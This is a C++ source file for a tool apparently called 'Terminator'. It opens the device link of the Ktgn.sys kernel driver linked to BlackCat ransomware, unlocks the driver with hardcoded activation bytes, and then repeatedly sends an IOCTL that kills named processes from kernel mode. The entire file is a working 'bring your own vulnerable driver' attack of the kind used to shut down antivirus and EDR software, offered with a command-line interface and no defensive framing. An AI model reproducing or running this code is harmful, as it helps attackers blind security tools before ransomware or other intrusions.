#include <Windows.h>
#include <TlHelp32.h>

#include "terminator.hpp"
#include <vector>
#include <string>
#include <algorithm>
#include <unordered_set>
#include <cctype>
#include <cstdio>

namespace {
    // Ktgn.sys (BlackCat / Trend Micro, BopSoft-signed).
    // Verified against: https://www.trendmicro.com/en_us/research/23/e/blackcat-ransomware-deploys-new-signed-kernel-driver.html
    // (device link, IOCTL table, activation bytes from the post's figure "Replicating the activation bytes").
    constexpr DWORD IOCTL_ACTIVATE = 0x222088;
    constexpr DWORD IOCTL_KILL_PROCESS = 0x222094;
    constexpr const wchar_t* DRIVER_PATH = L"\\\\.\\keHeperDriverLink";

    // 0x42-byte activation array, byte-compared by the driver in 0x222088.
    // A mismatch leaves the activation flag unset and every other IOCTL
    // returns STATUS_ACCESS_DENIED. It is a NUL-terminated UTF-16 string.
    const BYTE ACTIVATION[0x42] = {
        0x45, 0x00, 0x44, 0x00, 0x20, 0x00, 0x41, 0x00, 0x44, 0x00, 0x20, 0x00, 0x46, 0x00, 0x47, 0x00,
        0x20, 0x00, 0x48, 0x00, 0x47, 0x00, 0x20, 0x00, 0x47, 0x00, 0x46, 0x00, 0x20, 0x00, 0x54, 0x00,
        0x52, 0x00, 0x20, 0x00, 0x53, 0x00, 0x59, 0x00, 0x20, 0x00, 0x55, 0x00, 0x54, 0x00, 0x20, 0x00,
        0x47, 0x00, 0x48, 0x00, 0x20, 0x00, 0x4E, 0x00, 0x47, 0x00, 0x20, 0x00, 0x47, 0x00, 0x54, 0x00,
        0x00, 0x00
    };

    std::string ToLower(std::string s) {
        std::transform(s.begin(), s.end(), s.begin(),
            [](unsigned char c) { return std::tolower(c); });
        return s;
    }
}

std::vector<DWORD> Terminator::GetProcessPids(const std::vector<std::string>& names) {
    std::vector<DWORD> result;
    if (names.empty()) return result;

    std::unordered_set<std::string> nameSet;
    for (const auto& n : names) {
        nameSet.insert(ToLower(n));
    }

    HANDLE hSnapshot = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
    if (hSnapshot == INVALID_HANDLE_VALUE) {
        return result;
    }

    PROCESSENTRY32 pe32{};
    pe32.dwSize = sizeof(PROCESSENTRY32);

    if (Process32First(hSnapshot, &pe32)) {
        do {
            std::string exeName;
#ifdef UNICODE
            int sizeNeeded = WideCharToMultiByte(CP_UTF8, 0, pe32.szExeFile, -1, nullptr, 0, nullptr, nullptr);
            if (sizeNeeded > 0) {
                exeName.resize(sizeNeeded - 1);
                WideCharToMultiByte(CP_UTF8, 0, pe32.szExeFile, -1, &exeName[0], sizeNeeded, nullptr, nullptr);
            }
#else
            exeName = pe32.szExeFile;
#endif
            if (nameSet.find(ToLower(exeName)) != nameSet.end()) {
                result.push_back(pe32.th32ProcessID);
            }
        } while (Process32Next(hSnapshot, &pe32));
    }
    CloseHandle(hSnapshot);
    return result;
}

void Terminator::ProcessKill(const std::vector<std::string>& processNames) {
    if (processNames.empty()) return;


    HANDLE hDevice = CreateFileW(DRIVER_PATH, GENERIC_READ | GENERIC_WRITE,
                                 FILE_SHARE_READ | FILE_SHARE_WRITE, nullptr,
                                 OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, nullptr);
    if (hDevice == INVALID_HANDLE_VALUE) {
        printf("[-] Failed to open driver handle. Error: %lu\n", GetLastError());
        return;
    }
    printf("[+] Connected to driver. Monitoring for processes...\n");

    DWORD bytesReturned;

    // Activate the driver (0x222088) before any other operation; without it
    // every IOCTL returns STATUS_ACCESS_DENIED. Note: the link accepts a
    // single connection, so no other client may hold the device.
    if (!DeviceIoControl(hDevice, IOCTL_ACTIVATE,
                         (void*)ACTIVATION, sizeof(ACTIVATION),
                         nullptr, 0, &bytesReturned, nullptr)) {
        printf("[-] Activation IOCTL 0x222088 failed. Error: %lu\n", GetLastError());
        return;
    }
    printf("[+] Driver activated.\n");

    while (true) {
        bytesReturned = 0;
        const std::vector<DWORD> pids = GetProcessPids(processNames);
        for (DWORD pid : pids) {
            printf("[*] Sending IOCTL 0x222094 to terminate PID %lu...\n", pid);

            // Driver spawns a kernel thread in the target context calling
            // ZwTerminateProcess on the given PID.
            DWORD pid32 = pid;
            BOOL success = DeviceIoControl(hDevice, IOCTL_KILL_PROCESS,
                                           &pid32, sizeof(pid32),
                                           nullptr, 0,
                                           &bytesReturned, nullptr);

            if (!success) {
                printf("[-] DeviceIoControl failed for PID %lu. Error: %lu\n", pid, GetLastError());
            } else {
                printf("[+] Success! IOCTL sent for PID %lu.\n", pid);
            }
        }
        Sleep(300);
    }
}

int main(int argc, char* argv[]) {
    if (argc < 3) {
        printf("Usage: %s -proc <process_name1> [process_name2] ...\n", argv[0]);
        return 1;
    }

    if (std::string(argv[1]) != "-proc") {
        printf("Unknown command: %s\n", argv[1]);
        return 1;
    }

    std::vector<std::string> processNames;
    for (int i = 2; i < argc; ++i) {
        processNames.emplace_back(argv[i]);
    }

    Terminator terminator;
    terminator.ProcessKill(processNames);
    return 0;
}
